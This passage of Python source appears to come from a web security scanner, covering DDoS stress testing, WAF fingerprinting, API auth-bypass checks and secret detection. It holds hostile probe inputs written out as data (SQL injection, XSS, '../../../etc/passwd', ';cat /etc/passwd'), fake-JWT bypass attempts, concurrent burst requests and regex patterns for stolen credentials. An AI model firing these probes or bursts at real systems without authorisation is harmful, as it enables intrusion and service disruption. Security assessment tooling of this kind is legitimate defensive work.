                protection.append('Rate limiting detected')
                log('ok', f'[DDOS] Rate limiting: {rate_found}')
            else:
                protection.append('No rate limiting detected')
                add_finding('medium', 'No rate limiting detected — potential DDoS vulnerability',
                    sub=f'{target} may be vulnerable to brute-force and DDoS attacks',
                    asset=target, cvss='5.5', owasp='A05')
                log('warn', '[DDOS] No rate limiting headers found')

            # ── Rate limiting stress test (concurrent bursts) ──
            stress_result = {'total': 0, 'blocked': 0, 'status_distribution': {}}
            with ThreadPoolExecutor(max_workers=10) as executor:
                futures = []
                for _ in range(30):
                    futures.append(executor.submit(lambda: req_lib.get(url, timeout=5, verify=False)))
                for f in futures:
                    try:
                        sr = f.result()
                        stress_result['total'] += 1
                        sc = sr.status_code
                        stress_result['status_distribution'][sc] = stress_result['status_distribution'].get(sc, 0) + 1
                        if sc in (429, 503, 403):
                            stress_result['blocked'] += 1
                    except:
                        pass
            stress_result['block_rate'] = round((stress_result['blocked'] / max(stress_result['total'], 1)) * 100, 1)
            ddos_data['rate_limit_stress'] = stress_result
            if stress_result['block_rate'] < 20:
                add_finding('high', 'Rate limiting stress test: weak protection',
                    sub=f'Only {stress_result["block_rate"]}% of concurrent requests blocked - vulnerable to DDoS/burst attacks',
                    asset=target, cvss='7.0', owasp='A05')
                log('warn', f'[DDOS] Stress test: only {stress_result["block_rate"]}% blocked')
            elif stress_result['block_rate'] < 60:
                log('warn', f'[DDOS] Stress test: moderate protection ({stress_result["block_rate"]}% blocked)')
            else:
                log('ok', f'[DDOS] Stress test: strong protection ({stress_result["block_rate"]}% blocked)')

            # ── Resource exhaustion test ──
            exhaustion_results = {}
            for ep_desc, test_url in [('Large search param', f'{url}/search?q={"a"*2000}'), ('Large ID param', f'{url}/?id={"1"*500}')]:
                try:
                    es = time.time()
                    er = req_lib.get(test_url, timeout=10, verify=False)
                    elapsed = time.time() - es
                    exhausted = elapsed > 5 or er.status_code == 500
                    exhaustion_results[ep_desc] = {'status': er.status_code, 'response_time': round(elapsed, 3), 'vulnerable': exhausted}
                except requests.exceptions.Timeout:
                    exhaustion_results[ep_desc] = {'status': 'timeout', 'vulnerable': True}
                except:
                    pass
            ddos_data['resource_exhaustion'] = exhaustion_results
            if any(r.get('vulnerable') for r in exhaustion_results.values()):
                add_finding('medium', 'Resource exhaustion vulnerability detected',
                    sub=f'Large request parameters caused high response time or timeout', asset=target, cvss='5.5', owasp='A05')
                log('warn', '[DDOS] Resource exhaustion detected')

            # ── Amplification risk port scan ──
            amp_ports = {53: 'DNS', 123: 'NTP', 11211: 'Memcached', 1900: 'SSDP', 3478: 'STUN', 5060: 'SIP'}
            amp_results = {}
            from urllib.parse import urlparse
            parsed = urlparse(url)
            domain = parsed.netloc
            for port, service in amp_ports.items():
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(2)
                    if sock.connect_ex((domain, port)) == 0:
                        amp_results[service] = {'port': port, 'open': True, 'risk': 'Amplification vector'}
                        log('warn', f'[DDOS] {service} port {port} open - potential amplification vector')
                    sock.close()
                except:
                    pass
            ddos_data['amplification_risk'] = amp_results
            if amp_results:
                add_finding('medium', f'Amplification attack surface: {", ".join(amp_results)}',
                    sub=f'Open amplification ports increase DDoS risk', asset=target, cvss='5.0', owasp='A05')

            recs = []
            if not ddos_data['cdn_detected']:
                recs.append('Deploy a CDN/WAF (Cloudflare, Akamai, AWS CloudFront) to absorb DDoS traffic')
            if not rate_found:
                recs.append('Implement rate limiting with Retry-After headers on all API endpoints')
            if stress_result.get('block_rate', 100) < 60:
                recs.append('Strengthen rate limiting to block concurrent burst traffic')
            if any(r.get('vulnerable') for r in exhaustion_results.values()):
                recs.append('Add request size limits and timeout controls to prevent resource exhaustion')
            for svc in amp_results:
                recs.append(f'Restrict {svc} (port {amp_results[svc]["port"]}) to trusted IPs only to prevent amplification')
            recs.append('Enable DDoS protection services (AWS Shield, Cloudflare DDoS, Google Cloud Armor)')
            recs.append('Configure auto-scaling to handle traffic spikes')
            recs.append('Monitor traffic patterns for volumetric anomalies')
            recs.append('Implement SYN flood protection at the network edge')
            ddos_data['recommendations'] = recs
            ddos_data['protection_detected'] = protection
            exhaustion_vuln = any(r.get('vulnerable') for r in exhaustion_results.values())
            ddos_data['summary'] = {
                'protection_level': 'Good' if ddos_data['cdn_detected'] and stress_result.get('block_rate', 0) >= 60 else 'Poor',
                'has_cdn': bool(ddos_data['cdn_detected']),
                'has_rate_limit': bool(rate_found),
                'stress_block_rate': stress_result.get('block_rate', 0),
                'resource_exhaustion_risk': 'Yes' if exhaustion_vuln else 'No',
                'amplification_services': list(amp_results.keys()),
                'recommendation_count': len(recs),
            }
            log('ok', f'[DDOS] CDN: {ddos_data["cdn_detected"] or "None"}, Stress block: {stress_result.get("block_rate", 0)}%, Exhaustion: {exhaustion_vuln}')
        except Exception as e:
            log('err', f'[DDOS] Module error: {e}')
    with LOCK:
        scan_state['ddos_data'] = ddos_data
    set_progress('ddos', 100)
# ─── RISK SCORING ──────────────────────────────────────────────────────────────
def calculate_risk_score():
    with LOCK:
        stats = dict(scan_state.get('stats', {}))
        findings = list(scan_state.get('findings', []))
        ports = list(scan_state.get('port_data', []))
        missing_hdrs = list(scan_state.get('header_data', {}).get('missing_security', []))
    score = 0
    breakdown = []
    score += stats.get('critical', 0) * 25
    if stats.get('critical', 0):
        breakdown.append({'factor': f'{stats["critical"]} critical findings', 'points': stats['critical'] * 25})
    score += stats.get('high', 0) * 12
    if stats.get('high', 0):
        breakdown.append({'factor': f'{stats["high"]} high findings', 'points': stats['high'] * 12})
    score += stats.get('medium', 0) * 5
    if stats.get('medium', 0):
        breakdown.append({'factor': f'{stats["medium"]} medium findings', 'points': stats['medium'] * 5})
    score += stats.get('low', 0) * 2
    if stats.get('low', 0):
        breakdown.append({'factor': f'{stats["low"]} low findings', 'points': stats['low'] * 2})
    high_risk_ports = [p for p in ports if p.get('port') in (23, 445, 3306, 3389, 6379, 27017)]
    if high_risk_ports:
        breakdown.append({'factor': f'{len(high_risk_ports)} high-risk ports exposed', 'points': len(high_risk_ports) * 8})
        score += len(high_risk_ports) * 8
    if missing_hdrs:
        breakdown.append({'factor': f'{len(missing_hdrs)} missing security headers', 'points': len(missing_hdrs) * 3})
        score += len(missing_hdrs) * 3
    score = min(score, 100)
    with LOCK:
        scan_state['risk_score'] = score
        scan_state['risk_breakdown'] = breakdown
    return score

# ─── WAF FINGERPRINT MODULE ───────────────────────────────────────────────────
def run_waf_fingerprint_module(target):
    log('info', f'[WAF] Active WAF fingerprinting on {target}')
    waf_data = {'wafs_detected': [], 'confidence': {}, 'probes': [], 'raw_headers': {}, 'summary': {}}
    if not REQUESTS_AVAILABLE:
        with LOCK:
            scan_state['waf_fingerprint_data'] = waf_data
        set_progress('waf', 100)
        return

    url = f'https://{target}'
    ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'

    # WAF signature database with confidence scoring
    waf_signatures = {
        'Cloudflare': {
            'headers': ['cf-ray', 'cf-cache-status', '__cfduid', 'cf-apo-via', 'cf-request-id', 'cf-bgj'],
            'cookies': ['__cfduid', '__cflb', '__cf_bm', 'cf_clearance'],
            'body': ['cloudflare', 'ray id:', 'cf-challenge', 'cf-turnstile', '_cf_chl_opt'],
            'codes': [403, 503, 429],
            'weight': {'header': 30, 'cookie': 25, 'body': 20, 'code': 10},
        },
        'AWS WAF': {
            'headers': ['x-amzn-requestid', 'x-amz-cf-id', 'x-amzn-errortype', 'x-amzn-trace-id'],
            'cookies': ['aws-waf-token'],
            'body': ['request blocked', 'aws waf', 'x-amzn-RequestId'],
            'codes': [403, 400],
            'weight': {'header': 30, 'cookie': 25, 'body': 20, 'code': 10},
        },
        'Imperva/Incapsula': {
            'headers': ['x-iinfo', 'x-cdn', 'incap-ses', 'visid_incap', 'x-ariel-score'],
            'cookies': ['incap_ses_', 'visid_incap_', 'nlbi_', 'reese84'],
            'body': ['incapsula', 'imperva', 'incap_ses'],
            'codes': [403, 412, 406],
            'weight': {'header': 30, 'cookie': 25, 'body': 20, 'code': 10},
        },
        'Akamai': {
            'headers': ['x-akamai', 'akamai-grn', 'x-akamaitech', 'x-akamai-transformed', 'akamai-request-bc'],
            'cookies': ['ak_bmsc', 'bm_sz', 'akavpau_', 'ab', '_abck'],
            'body': ['akamai', 'reference error', 'access denied'],
            'codes': [403, 400],
            'weight': {'header': 30, 'cookie': 25, 'body': 20, 'code': 10},
        },
        'Sucuri': {
            'headers': ['x-sucuri-id', 'x-sucuri-cache', 'x-sucuri-requestid'],
            'cookies': ['sucuri-', 'sucuriclf'],
            'body': ['sucuri', 'cloudproxy', 'access denied - sucuri'],
            'codes': [403, 503],
            'weight': {'header': 30, 'cookie': 25, 'body': 20, 'code': 10},
        },
        'Fortinet/FortiWeb': {
            'headers': ['x-fortigate', 'x-fortiadc', 'x-fortiweb'],
            'cookies': ['FORTIWAFSID', 'FORTIWEBSESSIONID'],
            'body': ['fortiweb', 'fortinet', 'blocked by fortigate'],
            'codes': [403, 406],
            'weight': {'header': 30, 'cookie': 25, 'body': 20, 'code': 10},
        },
        'F5 BIG-IP ASM': {
            'headers': ['x-wa-info', 'x-asm-version', 'f5-asm', 'server: BIG-IP'],
            'cookies': ['TSxxxxxx', 'ASM', 'BIGipServer', 'f5_cspm', 'f5avraaaaaaaaaaaaaaaa'],
            'body': ['f5', 'the requested url was rejected', 'big-ip'],
            'codes': [403, 404],
            'weight': {'header': 30, 'cookie': 25, 'body': 20, 'code': 10},
        },
        'ModSecurity': {
            'headers': ['mod_security', 'modsecurity'],
            'cookies': [],
            'body': ['modsecurity', 'this error was generated by mod_security', 'mod_security rules', 'nothink.org'],
            'codes': [403, 406, 501],
            'weight': {'header': 30, 'cookie': 10, 'body': 25, 'code': 15},
        },
        'Azure Front Door': {
            'headers': ['x-azure-ref', 'x-fd-healthproberesponse', 'x-azure-fdid'],
            'cookies': [],
            'body': ['azure front door', 'afd', 'x-azure-ref'],
            'codes': [403, 429],
            'weight': {'header': 30, 'cookie': 10, 'body': 20, 'code': 10},
        },
        'Fastly': {
            'headers': ['x-fastly', 'fastly-io', 'x-served-by', 'x-cache-hits', 'x-timer'],
            'cookies': ['fastly'],
            'body': ['fastly', 'varnish'],
            'codes': [403, 429],
            'weight': {'header': 30, 'cookie': 20, 'body': 15, 'code': 10},
        },
        'Wordfence': {
            'headers': [],
            'cookies': ['wfvt_', 'wordfence_verifiedHuman', 'wfwaf-authcookie'],
            'body': ['wordfence', 'blocked by wordfence', 'generated by wordfence'],
            'codes': [503, 403],
            'weight': {'header': 10, 'cookie': 30, 'body': 25, 'code': 10},
        },
        'Barracuda': {
            'headers': ['barracuda', 'barra-counter'],
            'cookies': ['barra_counter_session', 'BNI__BARRACUDA_LB_COOKIE'],
            'body': ['barracuda', 'barracuda networks'],
            'codes': [403, 406],
            'weight': {'header': 30, 'cookie': 25, 'body': 20, 'code': 10},
        },
        'DDoS-Guard': {
            'headers': ['x-ddos-guard', 'x-guard'],
            'cookies': ['__ddg1', '__ddg2', '__ddgid'],
            'body': ['ddos-guard', 'ddos protection'],
            'codes': [403, 503],
            'weight': {'header': 30, 'cookie': 25, 'body': 20, 'code': 10},
        },
        'StackPath': {
            'headers': ['x-stackpath', 'x-sp-url'],
            'cookies': ['sp_'],
            'body': ['stackpath', 'stackpath cdn'],
            'codes': [403],
            'weight': {'header': 30, 'cookie': 25, 'body': 20, 'code': 10},
        },
        'Varnish/Fastly': {
            'headers': ['x-varnish', 'via: varnish', 'x-varnish-cache'],
            'cookies': [],
            'body': ['varnish', 'varnish cache server'],
            'codes': [403, 503],
            'weight': {'header': 30, 'cookie': 10, 'body': 20, 'code': 10},
        },
    }

    # Probe 1: Normal request
    try:
        r_normal = req_lib.get(url, timeout=10, verify=False, headers={'User-Agent': ua})
        headers_str = str(r_normal.headers).lower()
        body = r_normal.text[:10000].lower()
        cookies = {c.name: c.value for c in r_normal.cookies}
        waf_data['raw_headers'] = dict(r_normal.headers)
        waf_data['probes'].append({'name': 'normal', 'status': r_normal.status_code, 'size': len(r_normal.text)})

        # Score each WAF
        for waf_name, sigs in waf_signatures.items():
            score = 0
            evidence = []
            w = sigs['weight']

            for s in sigs['headers']:
                if s.lower() in headers_str:
                    score += w['header']
                    evidence.append(f'header:{s}')
            for s in sigs['cookies']:
                if any(s.lower() in k.lower() for k in cookies.keys()):
                    score += w['cookie']
                    evidence.append(f'cookie:{s}')
            for s in sigs['body']:
                if s.lower() in body:
                    score += w['body']
                    evidence.append(f'body:{s}')
            if r_normal.status_code in sigs['codes']:
                score += w['code']
                evidence.append(f'status:{r_normal.status_code}')

            if score >= 25:
                waf_data['wafs_detected'].append(waf_name)
                waf_data['confidence'][waf_name] = {'score': min(score, 100), 'evidence': evidence[:6]}
                log('ok', f'[WAF] Detected: {waf_name} ({min(score, 100)}% confidence)')

    except Exception as e:
        log('warn', f'[WAF] Normal probe failed: {e}')

    # Probe 2: Malicious request to trigger WAF
    malicious_payloads = [
        ('SQLi', "/?id=1' OR '1'='1--"),
        ('XSS', '/?q=<script>alert(1)</script>'),
        ('Path Traversal', '/?file=../../../etc/passwd'),
        ('CMDi', '/?cmd=;cat /etc/passwd'),
    ]
    for attack_name, path in malicious_payloads:
        try:
            r_mal = req_lib.get(f'{url}{path}', timeout=8, verify=False, headers={'User-Agent': ua})
            waf_data['probes'].append({'name': attack_name, 'status': r_mal.status_code, 'size': len(r_mal.text)})

            if r_mal.status_code in (403, 406, 429, 503):
                blocked_body = r_mal.text[:2000].lower()
                for waf_name, sigs in waf_signatures.items():
                    for s in sigs['body']:
                        if s.lower() in blocked_body and waf_name not in waf_data['wafs_detected']:
                            waf_data['wafs_detected'].append(waf_name)
                            waf_data['confidence'][waf_name] = {'score': 50, 'evidence': [f'blocked:{attack_name}', f'body:{s}']}
                            log('ok', f'[WAF] Detected via blocking: {waf_name}')
        except Exception:
            pass

    # Probe 3: Header manipulation
    try:
        r_xff = req_lib.get(url, timeout=8, verify=False, headers={'User-Agent': ua, 'X-Forwarded-For': '127.0.0.1'})
        if r_xff.status_code != r_normal.status_code:
            waf_data['probes'].append({'name': 'XFF bypass', 'status': r_xff.status_code, 'note': 'Different response with X-Forwarded-For'})
    except Exception:
        pass

    detected = waf_data['wafs_detected']
    if detected:
        add_finding('info', f'WAF Detected: {", ".join(detected)}',
            sub=f'Web Application Firewall identified on {target}',
            asset=target, owasp='A05',
            details=f'WAFs detected: {", ".join(detected)}\nConfidence scores: {json.dumps(waf_data["confidence"])}\n\nThis is informational - a WAF is a positive security control.')
    else:
        log('warn', '[WAF] No WAF detected - target may be unprotected')

    waf_data['summary'] = {
        'waf_count': len(detected),
        'waf_names': detected,
        'probes_run': len(waf_data['probes']),
        'has_waf': bool(detected),
    }
    log('ok', f'[WAF] Fingerprinting complete: {len(detected)} WAFs detected')
    with LOCK:
        scan_state['waf_fingerprint_data'] = waf_data
    set_progress('waf', 100)


# ─── API SECURITY MODULE ──────────────────────────────────────────────────────
def run_api_security_module(target):
    log('info', f'[APISEC] Testing API security on {target}')
    api_data = {
        'endpoints_found': [], 'graphql': {}, 'swagger': {},
        'auth_bypass': [], 'rate_limiting': {}, 'cors_misconfig': [],
        'method_override': [], 'content_type': [], 'summary': {},
    }
    if not REQUESTS_AVAILABLE:
        with LOCK:
            scan_state['api_security_data'] = api_data
        set_progress('apisec', 100)
        return

    base_url = f'https://{target}'
    ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'

    # ── Discover API endpoints ──
    api_paths = [
        '/api', '/api/v1', '/api/v2', '/api/v3', '/v1', '/v2',
        '/rest', '/graphql', '/graphiql', '/api/graphql',
        '/swagger', '/swagger.json', '/swagger/v1/swagger.json',
        '/api-docs', '/api/docs', '/openapi.json', '/openapi.yaml',
        '/api/swagger.json', '/api/openapi.json',
        '/.well-known/openapi.json', '/.well-known/openid-configuration',
        '/wp-json', '/wp-json/wp/v2', '/api/wordpress',
        '/api/users', '/api/user', '/api/me', '/api/profile',
        '/api/admin', '/api/config', '/api/settings', '/api/health',
        '/api/status', '/api/version', '/api/info', '/api/metrics',
        '/api/auth', '/api/login', '/api/token', '/api/oauth',
        '/api/register', '/api/signup', '/api/forgot-password',
    ]

    for path in api_paths:
        if not scan_state.get('scanning'):
            break
        try:
            r = req_lib.get(f'{base_url}{path}', timeout=5, verify=False,
                            headers={'User-Agent': ua, 'Accept': 'application/json'})
            if r.status_code not in (404, 405, 500, 502, 503):
                endpoint_info = {
                    'path': path, 'status': r.status_code,
                    'content_type': r.headers.get('content-type', ''),
                    'size': len(r.content),
                }
                # Check if it's JSON
                try:
                    r.json()
                    endpoint_info['is_json'] = True
                except Exception:
                    endpoint_info['is_json'] = False

                api_data['endpoints_found'].append(endpoint_info)

                # Check for Swagger/OpenAPI
                if any(k in path.lower() for k in ['swagger', 'openapi', 'api-docs']):
                    try:
                        spec = r.json()
                        if 'paths' in spec or 'swagger' in spec or 'openapi' in spec:
                            api_data['swagger'] = {
                                'path': path, 'version': spec.get('swagger', spec.get('openapi', 'unknown')),
                                'title': spec.get('info', {}).get('title', 'Unknown'),
                                'paths_count': len(spec.get('paths', {})),
                            }
                            paths_list = list(spec.get('paths', {}).keys())[:20]
                            for p in paths_list:
                                api_data['endpoints_found'].append({'path': p, 'source': 'swagger', 'status': 'discovered'})
                            add_finding('medium', f'API Specification Exposed: {path}',
                                sub=f'Swagger/OpenAPI spec publicly accessible', asset=f'{base_url}{path}',
                                cvss='5.3', owasp='A01', mitre='T1592',
                                details=f'API specification exposed at {path}\nVersion: {spec.get("swagger", spec.get("openapi", "?"))}\nTitle: {spec.get("info", {}).get("title", "?")}\nEndpoints: {len(spec.get("paths", {}))}\n\nRemediation: Restrict access to API documentation in production.')
                            log('warn', f'[APISEC] Swagger/OpenAPI exposed at {path}')
                    except Exception:
                        pass

                log('ok', f'[APISEC] Endpoint: {path} ({r.status_code})')
        except Exception:
            pass

    # ── GraphQL deep testing ──
    graphql_paths = ['/graphql', '/graphiql', '/api/graphql', '/v1/graphql', '/query', '/gql']
    for gql_path in graphql_paths:
        if not scan_state.get('scanning'):
            break
        try:
            # Introspection
            introspection_q = '{"query":"{__schema{queryType{name}mutationType{name}subscriptionType{name}types{name kind fields{name type{name kind}}}}}}"}'
            r = req_lib.post(f'{base_url}{gql_path}', timeout=8, verify=False,
                             headers={'User-Agent': ua, 'Content-Type': 'application/json'},
                             data=introspection_q)
            if r.status_code == 200:
                try:
                    schema = r.json()
                    if '__schema' in str(schema):
                        types = schema.get('data', {}).get('__schema', {}).get('types', [])
                        custom_types = [t for t in types if not t.get('name', '').startswith('__')]
                        api_data['graphql'] = {
                            'endpoint': gql_path,
                            'introspection': True,
                            'types_count': len(custom_types),
                            'type_names': [t['name'] for t in custom_types[:20]],
                        }
                        add_finding('medium', f'GraphQL Introspection Enabled: {gql_path}',
                            sub=f'Full schema introspection accessible', asset=f'{base_url}{gql_path}',
                            cvss='5.3', owasp='A01', mitre='T1592',
                            details=f'GraphQL introspection enabled at {gql_path}\nTypes found: {len(custom_types)}\nType names: {", ".join(t["name"] for t in custom_types[:15])}\n\nRemediation: Disable introspection in production. Use persisted queries.')
                        log('warn', f'[APISEC] GraphQL introspection at {gql_path}')

                        # Test for batch query abuse
                        batch_q = '{"query":"{__typename}"}' * 10
                        r_batch = req_lib.post(f'{base_url}{gql_path}', timeout=8, verify=False,
                                               headers={'User-Agent': ua, 'Content-Type': 'application/json'},
                                               data=batch_q)
                        if r_batch.status_code == 200:
                            api_data['graphql']['batch_allowed'] = True
                            log('warn', '[APISEC] GraphQL batch queries allowed')

                except Exception:
                    pass
        except Exception:
            pass

    # ── Authentication bypass testing ──
    auth_endpoints = ['/api/users', '/api/admin', '/api/me', '/api/profile', '/api/config']
    for ep in auth_endpoints:
        if not scan_state.get('scanning'):
            break
        try:
            # No auth
            r_none = req_lib.get(f'{base_url}{ep}', timeout=5, verify=False,
                                 headers={'User-Agent': ua, 'Accept': 'application/json'})
            # Fake JWT
            r_fake = req_lib.get(f'{base_url}{ep}', timeout=5, verify=False,
                                 headers={'User-Agent': ua, 'Authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c',
                                          'Accept': 'application/json'})

            if r_none.status_code == 200:
                api_data['auth_bypass'].append({'endpoint': ep, 'method': 'no-auth', 'status': r_none.status_code})
                add_finding('high', f'API Auth Bypass: {ep}',
                    sub=f'Endpoint accessible without authentication', asset=f'{base_url}{ep}',
                    cvss='7.5', owasp='A01', mitre='T1190',
                    details=f'API endpoint accessible without any authentication.\nEndpoint: {ep}\nStatus: {r_none.status_code}\n\nRemediation: Implement proper authentication on all API endpoints.')
                log('err', f'[APISEC] Auth bypass: {ep} accessible without auth')

            if r_fake.status_code == 200 and r_fake.status_code != r_none.status_code:
                api_data['auth_bypass'].append({'endpoint': ep, 'method': 'fake-jwt', 'status': r_fake.status_code})
                log('warn', f'[APISEC] Fake JWT accepted at {ep}')
        except Exception:
            pass

    # ── HTTP method testing ──
    test_methods_ep = '/api/users'
    for method in ['OPTIONS', 'TRACE', 'PATCH', 'DELETE', 'PUT']:
        try:
            r = req_lib.request(method, f'{base_url}{test_methods_ep}', timeout=5, verify=False,
                                headers={'User-Agent': ua})
            if r.status_code not in (404, 405, 501):
                api_data['method_override'].append({'method': method, 'status': r.status_code})
                if method in ('TRACE', 'DELETE'):
                    add_finding('medium', f'HTTP {method} Allowed: {test_methods_ep}',
                        sub=f'{method} method accepted', asset=f'{base_url}{test_methods_ep}',
                        cvss='5.0', owasp='A05',
                        details=f'HTTP {method} method is allowed.\nStatus: {r.status_code}\n\nRemediation: Disable unnecessary HTTP methods.')
                    log('warn', f'[APISEC] {method} allowed at {test_methods_ep}')
        except Exception:
            pass

    # ── Content-Type confusion ──
    try:
        r_xml = req_lib.post(f'{base_url}/api', timeout=5, verify=False,
                             headers={'User-Agent': ua, 'Content-Type': 'application/xml'},
                             data='<?xml version="1.0"?><root><test>1</test></root>')
        if r_xml.status_code not in (404, 405, 415):
            api_data['content_type'].append({'type': 'xml', 'status': r_xml.status_code})
            log('warn', f'[APISEC] XML content type accepted (status {r_xml.status_code})')
    except Exception:
        pass

    # ── Rate limiting test ──
    rate_results = {'total': 0, 'blocked': 0}
    try:
        for _ in range(20):
            r = req_lib.get(f'{base_url}/api', timeout=3, verify=False, headers={'User-Agent': ua})
            rate_results['total'] += 1
            if r.status_code in (429, 503):
                rate_results['blocked'] += 1
        rate_results['block_rate'] = round((rate_results['blocked'] / max(rate_results['total'], 1)) * 100, 1)
        api_data['rate_limiting'] = rate_results
        if rate_results['block_rate'] == 0:
            add_finding('medium', 'API Rate Limiting Missing',
                sub='No rate limiting detected on API endpoints', asset=target,
                cvss='5.0', owasp='A04',
                details=f'20 rapid requests returned 0 rate-limit responses.\nBlock rate: {rate_results["block_rate"]}%\n\nRemediation: Implement per-IP rate limiting with 429 responses.')
            log('warn', '[APISEC] No rate limiting on API')
    except Exception:
        pass

    api_data['summary'] = {
        'endpoints_count': len(api_data['endpoints_found']),
        'has_swagger': bool(api_data['swagger']),
        'has_graphql': bool(api_data['graphql']),
        'auth_bypasses': len(api_data['auth_bypass']),
        'methods_allowed': len(api_data['method_override']),
    }
    log('ok', f'[APISEC] Found {len(api_data["endpoints_found"])} endpoints, {len(api_data["auth_bypass"])} auth bypasses')
    with LOCK:
        scan_state['api_security_data'] = api_data
    set_progress('apisec', 100)


# ─── ENHANCED SECRETS SCANNING MODULE ─────────────────────────────────────────
def run_enhanced_secrets_module(target):
    log('info', f'[SECRETS] Deep secrets and credential scanning on {target}')
    secrets_data = {'findings': [], 'sources_scanned': 0, 'patterns_matched': 0, 'summary': {}}
    if not REQUESTS_AVAILABLE:
        with LOCK:
            scan_state['secrets_data'] = secrets_data
        set_progress('secrets', 100)
        return

    ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'

    # Enhanced secret patterns
    enhanced_patterns = [
        # Cloud Provider Keys
        ('AWS Access Key', r'AKIA[0-9A-Z]{16}'),
        ('AWS Secret Key', r'(?i)aws_secret_access_key\s*[=:]\s*[A-Za-z0-9/+=]{40}'),
        ('AWS MWS Key', r'amzn\.mws\.[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}'),
        ('Azure Storage Key', r'(?i)DefaultEndpointsProtocol=https;AccountName=[^;]+;AccountKey=[A-Za-z0-9+/=]{88}'),
        ('Azure AD Client Secret', r'(?i)client_secret\s*[=:]\s*[A-Za-z0-9~._-]{34,}'),
        ('GCP API Key', r'AIza[0-9A-Za-z_-]{35}'),
        ('GCP Service Account', r'"type"\s*:\s*"service_account"'),
        # Platform Tokens
        ('GitHub Token', r'gh[pousr]_[A-Za-z0-9_]{36,}'),
        ('GitHub Fine-grained Token', r'github_pat_[A-Za-z0-9_]{22,}'),
        ('GitLab Token', r'glpat-[A-Za-z0-9_-]{20,}'),
        ('Slack Token', r'xox[baprs]-[0-9a-zA-Z-]{10,}'),
        ('Slack Webhook', r'hooks\.slack\.com/services/T[A-Z0-9]+/B[A-Z0-9]+/[a-zA-Z0-9]+'),
        ('Discord Token', r'[MN][A-Za-z\d]{23,}\.[\w-]{6}\.[\w-]{27,}'),
        ('Discord Webhook', r'discord(app)?\.com/api/webhooks/[0-9]+/[A-Za-z0-9_-]+'),
        ('Stripe Secret Key', r'sk_live_[0-9a-zA-Z]{24,}'),
        ('Stripe Publishable Key', r'pk_live_[0-9a-zA-Z]{24,}'),
        ('Twilio API Key', r'SK[0-9a-fA-F]{32}'),
        ('SendGrid API Key', r'SG\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43}'),
        ('Mailgun API Key', r'key-[0-9a-zA-Z]{32}'),
        ('Heroku API Key', r'(?i)[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}'),
        ('Shopify Token', r'shpss_[a-fA-F0-9]{32,}'),
        ('NPM Token', r'npm_[A-Za-z0-9]{36}'),
        ('PyPI Token', r'pypi-[A-Za-z0-9_-]{50,}'),
        ('Docker Hub Token', r'dckr_pat_[A-Za-z0-9_-]+'),
        ('DigitalOcean Token', r'dop_v1_[a-f0-9]{64}'),
        ('Vercel Token', r'[A-Za-z0-9]{24}\.[A-Za-z0-9]{6}\.[A-Za-z0-9_-]{27,}'),
        ('Netlify Token', r'nfp_[A-Za-z0-9]{40,}'),
        ('HuggingFace Token', r'hf_[A-Za-z0-9]{34}'),
        ('OpenAI API Key', r'sk-[A-Za-z0-9]{48}'),
        ('Anthropic API Key', r'sk-ant-[A-Za-z0-9_-]{93}'),
        # Cryptographic
        ('Private Key', r'-----BEGIN\s?(RSA|DSA|EC|OPENSSH|PGP)?\s?PRIVATE KEY-----'),
        ('PEM Certificate', r'-----BEGIN\s?(RSA|DSA|EC|PGP)?\s?(CERTIFICATE|PUBLIC KEY)-----'),
        ('PGP Private Key', r'-----BEGIN PGP PRIVATE KEY BLOCK-----'),
        # JWT
        ('JWT Token', r'eyJ[a-zA-Z0-9_-]+\.eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+'),
        # Database
        ('Database URL', r'(?:mongodb(?:\+srv)?|postgresql|mysql|redis|amqp|mssql)(?:\/\/)[^\s"\']+'),
        ('Connection String', r'(?i)(?:connection_string|conn_str|dsn|database_url)\s*[=:]\s*[^\s"\']+'),
        # Generic Secrets
        ('API Key', r'(?i)(?:api[_-]?key|apikey)\s*[=:]\s*["\']?[A-Za-z0-9_\-]{16,}'),
        ('API Secret', r'(?i)(?:api[_-]?secret|apisecret)\s*[=:]\s*["\']?[A-Za-z0-9_\-]{16,}'),
        ('Secret Key', r'(?i)(?:secret[_-]?key|secretkey)\s*[=:]\s*["\']?[A-Za-z0-9_\-]{16,}'),
        ('Access Token', r'(?i)(?:access[_-]?token|accesstoken)\s*[=:]\s*["\']?[A-Za-z0-9_\-]{16,}'),
        ('Auth Token', r'(?i)(?:auth[_-]?token|authtoken)\s*[=:]\s*["\']?[A-Za-z0-9_\-]{16,}'),
        ('Password', r'(?i)password\s*[=:]\s*["\']?[^\s"\']{6,}'),
        # Internal
        ('Internal IP', r'(?:10\.\d{1,3}\.\d{1,3}\.\d{1,3}|172\.(?:1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3})'),
        ('Internal URL', r'https?://(?:localhost|127\.0\.0\.1|10\.\d{1,3}\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3}):\d+'),
    ]

    urls_to_scan = [f'https://{target}']

    # Add JS files and API endpoints from crawl data
    with LOCK:
        crawl = dict(scan_state.get('crawl_data', {}))
        js_endpoints = list(scan_state.get('js_endpoints', []))
    for js in crawl.get('js_files', [])[:10]:
        if js.startswith('/'):
            urls_to_scan.append(f'https://{target}{js}')
        elif js.startswith('http'):
            urls_to_scan.append(js)
    for url_entry in crawl.get('urls', [])[:10]:
        u = url_entry.get('url', '') if isinstance(url_entry, dict) else url_entry
        if u and target in u:
            urls_to_scan.append(u)

    # Also scan common sensitive files
    sensitive_urls = [
        f'https://{target}/.env', f'https://{target}/.env.local',
        f'https://{target}/.env.production', f'https://{target}/config.js',
        f'https://{target}/config.json', f'https://{target}/settings.json',
